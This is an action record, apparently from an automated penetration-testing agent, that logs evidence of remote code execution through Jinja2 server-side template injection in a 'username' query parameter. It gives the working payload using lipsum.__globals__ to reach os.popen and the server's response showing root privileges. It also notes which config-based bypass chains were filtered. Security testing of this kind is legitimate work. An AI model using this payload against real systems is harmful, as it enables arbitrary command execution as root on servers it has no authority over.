# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## RCE 确认\n\n- **注入点**: GET /?username=\n- **可用 payload**: `{{lipsum.__globals__['os'].popen('id').read()}}`\n- **响应**: `Welcome uid=0(root) gid=0(root) groups=0(root)!`\n- **被过滤的链**: `config.__class__.__init__.__globals__` 和 `config|attr()` 绕过链均返回 500，config 入口不可用\n- **权限**: root\n- **结论**: Jinja2 沙箱存在 lipsum.__globals__ 逃逸路径，RCE 可达","identifier":"ssti_rce_confirmed","next_movements":[{"id":"ssti_globals_chain_escape","op":"done"}],"server_name":""}
```

